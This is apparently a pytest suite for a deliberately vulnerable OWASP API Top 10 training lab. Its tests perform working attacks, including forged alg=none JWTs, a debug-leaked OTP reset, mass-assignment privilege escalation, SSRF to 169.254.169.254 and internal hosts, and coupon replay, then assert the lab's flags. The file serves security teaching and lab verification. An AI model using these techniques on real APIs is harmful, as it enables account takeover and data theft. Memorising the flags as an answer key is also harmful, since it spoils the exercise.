"""End-to-end verification of all OWASP API Top 10 (2023) exercises in vulnerable mode."""

from __future__ import annotations

import base64
import json

from fastapi.testclient import TestClient

from app.seed import LAB_FLAGS
from tests.helpers import login_token


def _b64url(data: dict[str, object]) -> str:
    raw = json.dumps(data, separators=(",", ":")).encode("utf-8")
    return base64.urlsafe_b64encode(raw).decode("utf-8").rstrip("=")


def test_api1_bola(vuln_client: TestClient) -> None:
    tok = login_token(vuln_client, "alice", "Alice123!")
    headers = {"Authorization": f"Bearer {tok}"}

    order = vuln_client.get("/api/v1/orders/2", headers=headers)
    assert order.status_code == 200
    assert order.json()["private_note"] == "FLAG{api1_order_private_note}"

    txs = vuln_client.get("/api/v1/wallets/2/transactions", headers=headers)
    assert txs.status_code == 200
    assert len(txs.json()) >= 1

    ticket = vuln_client.put(
        "/api/v1/tickets/3",
        headers=headers,
        json={"status": "closed"},
    )
    assert ticket.status_code == 200
    assert ticket.json()["internal_note"] == "FLAG{api1_ticket_internal_note}"


def test_api2_broken_auth(vuln_client: TestClient) -> None:
    unknown = vuln_client.post("/api/v1/auth/login", json={"username": "nobody", "password": "x"})
    wrong_pw = vuln_client.post("/api/v1/auth/login", json={"username": "alice", "password": "x"})
    assert unknown.json()["detail"] == "Unknown username"
    assert wrong_pw.json()["detail"] == "Incorrect password"

    # alg=none JWT bypass
    unsigned_token = f"{_b64url({'alg': 'none', 'typ': 'JWT'})}.{_b64url({'sub': '4', 'username': 'admin'})}."
    me = vuln_client.get("/api/v1/auth/me", headers={"Authorization": f"Bearer {unsigned_token}"})
    assert me.status_code == 200
    assert me.json()["username"] == "admin"
    assert me.json()["flag"] == "FLAG{api2_alg_none}"

    # Weak OTP reset & debug header leak
    bad_otp = vuln_client.post(
        "/api/v1/auth/reset-password",
        json={"username": "bob", "otp": "0000", "new_password": "NewBobPassword1!"},
    )
    assert bad_otp.status_code == 400
    leaked_otp = bad_otp.headers["X-Debug-OTP"]
    reset_ok = vuln_client.post(
        "/api/v1/auth/reset-password",
        json={"username": "bob", "otp": leaked_otp, "new_password": "NewBobPassword1!"},
    )
    assert reset_ok.status_code == 200
    assert reset_ok.json()["flag"] == "FLAG{api2_weak_otp_reset}"


def test_api3_bopla(vuln_client: TestClient) -> None:
    tok = login_token(vuln_client, "alice", "Alice123!")
    headers = {"Authorization": f"Bearer {tok}"}

    profile = vuln_client.get("/api/v1/users/1", headers=headers)
    assert profile.status_code == 200
    assert profile.json()["flag"] == "FLAG{api3_property_leak}"
    assert "password_hash" in profile.json()

    elevate = vuln_client.put(
        "/api/v1/users/me",
        headers=headers,
        json={"is_admin": True, "role": "admin", "balance": 99999, "is_premium": True},
    )
    assert elevate.status_code == 200
    assert elevate.json()["is_admin"] is True
    assert elevate.json()["flag"] == "FLAG{api3_mass_assignment}"


def test_api4_resource_consumption(vuln_client: TestClient) -> None:
    tok = login_token(vuln_client, "alice", "Alice123!")
    headers = {"Authorization": f"Bearer {tok}"}

    prods = vuln_client.get("/api/v1/products?limit=5000")
    assert prods.status_code == 200
    items = prods.json()
    assert len(items) == 120
    assert any(p.get("flag") == "FLAG{api4_unbounded_pagination}" for p in items)

    export = vuln_client.get("/api/v1/reports/export?rows=1000", headers=headers)
    assert export.status_code == 200
    assert export.json()["flag"] == "FLAG{api4_unbounded_query}"

    otp = vuln_client.post("/api/v1/auth/send-otp?username=alice")
    assert otp.status_code == 200
    assert otp.json()["simulated_messages_sent"] >= 1


def test_api5_bfla(vuln_client: TestClient) -> None:
    tok = login_token(vuln_client, "alice", "Alice123!")
    headers = {"Authorization": f"Bearer {tok}"}

    users = vuln_client.get("/api/v1/admin/users", headers=headers)
    assert users.status_code == 200
    assert any(u.get("flag") == "FLAG{api5_admin_function}" for u in users.json())

    refund = vuln_client.post("/api/v1/admin/refunds", headers=headers, json={"amount": 50})
    assert refund.status_code == 200
    assert refund.json()["flag"] == "FLAG{api5_refund}"

    patch = vuln_client.patch("/api/v1/users/2", headers=headers, json={"is_premium": True})
    assert patch.status_code == 200

    delete = vuln_client.delete("/api/v1/users/3", headers=headers)
    assert delete.status_code == 200


def test_api6_business_flows(vuln_client: TestClient) -> None:
    tok = login_token(vuln_client, "alice", "Alice123!")
    headers = {"Authorization": f"Bearer {tok}"}

    r1 = vuln_client.post("/api/v1/coupons/redeem", headers=headers, json={"code": "WELCOME100"})
    r2 = vuln_client.post("/api/v1/coupons/redeem", headers=headers, json={"code": "WELCOME100"})
    assert r1.status_code == 200 and r2.status_code == 200
    assert r2.json()["flag"] == "FLAG{api6_coupon_replay}"

    buy = vuln_client.post("/api/v1/products/1/buy", headers=headers)
    assert buy.status_code == 200
    assert buy.json()["flag"] == "FLAG{api6_drop_hoarding}"

    ref = vuln_client.post("/api/v1/referrals/claim", headers=headers, json={"code": "ALICE1"})
    assert ref.status_code == 200
    assert ref.json()["flag"] == "FLAG{api6_referral_farm}"


def test_api7_ssrf(vuln_client: TestClient) -> None:
    tok = login_token(vuln_client, "alice", "Alice123!")
    headers = {"Authorization": f"Bearer {tok}"}

    secrets_ssrf = vuln_client.post(
        "/api/v1/profile/avatar-from-url",
        headers=headers,
        json={"url": "http://partner:9000/internal/secrets"},
    )
    assert secrets_ssrf.status_code == 200
    assert secrets_ssrf.json()["flag"] == "FLAG{api7_ssrf}"
    assert "FLAG{api7_internal_partner}" in secrets_ssrf.json()["preview"]

    meta_ssrf = vuln_client.post(
        "/api/v1/profile/avatar-from-url",
        headers=headers,
        json={"url": "http://169.254.169.254/latest/meta-data"},
    )
    assert meta_ssrf.status_code == 200
    assert "FLAG{api7_mock_metadata}" in meta_ssrf.json()["preview"]

    reg = vuln_client.post(
        "/api/v1/webhooks/register",
        headers=headers,
        json={"url": "http://partner:9000/metadata"},
    )
    assert reg.status_code == 200
    wid = reg.json()["id"]
    deliver = vuln_client.post(f"/api/v1/webhooks/{wid}/deliver", headers=headers)
    assert deliver.status_code == 200
    assert deliver.json()["flag"] == "FLAG{api7_blind_ssrf}"
    assert "FLAG{api7_metadata}" in deliver.json()["delivered"]


def test_api8_misconfiguration(vuln_client: TestClient) -> None:
    env = vuln_client.get("/debug/env")
    assert env.status_code == 200
    assert env.json()["flag"] == "FLAG{api8_debug_env}"

    act = vuln_client.get("/actuator")
    assert act.status_code == 200
    assert act.json()["flag"] == "FLAG{api8_actuator}"

    swag = vuln_client.get("/swagger.json")
    assert swag.status_code == 200

    trace = vuln_client.request("TRACE", "/trace")
    assert trace.status_code == 200
    assert "FLAG{api8_trace}" in trace.text


def test_api9_inventory(vuln_client: TestClient) -> None:
    v0 = vuln_client.get("/api/v0/users")
    assert v0.status_code == 200
    assert any(u.get("flag") == "FLAG{api9_legacy_inventory}" for u in v0.json())

    beta = vuln_client.get("/api/beta/transactions")
    assert beta.status_code == 200

    staging = vuln_client.get("/api/staging/config")
    assert staging.status_code == 200
    assert staging.json()["flag"] == "FLAG{api9_staging_config}"


def test_api10_unsafe_consumption(vuln_client: TestClient) -> None:
    tok = login_token(vuln_client, "alice", "Alice123!")
    headers = {"Authorization": f"Bearer {tok}"}

    rates = vuln_client.get("/api/v1/partner/rates", headers=headers)
    assert rates.status_code == 200
    assert rates.json()["flag"] == "FLAG{api10_partner_trust}"
    assert rates.json()["admin_note"] == "FLAG{api10_partner_note}"

    credit = vuln_client.post(
        "/api/v1/partner/verify-credit",
        headers=headers,
        json={"is_verified": True, "amount": 50},
    )
    assert credit.status_code == 200
    assert credit.json()["credited"] is True
    assert credit.json()["flag"] == "FLAG{api10_untrusted_verification}"


def test_all_registered_flags_submittable_and_complete_scoreboard(vuln_client: TestClient) -> None:
    for _cat, flag, _desc in LAB_FLAGS:
        resp = vuln_client.post("/lab/flags/submit", json={"flag": flag})
        assert resp.status_code == 200, f"Flag rejected: {flag}"

    sb = vuln_client.get("/lab/scoreboard").json()
    assert sb["captured_flags"] == len(LAB_FLAGS)
    assert sb["categories_completed"] == 10
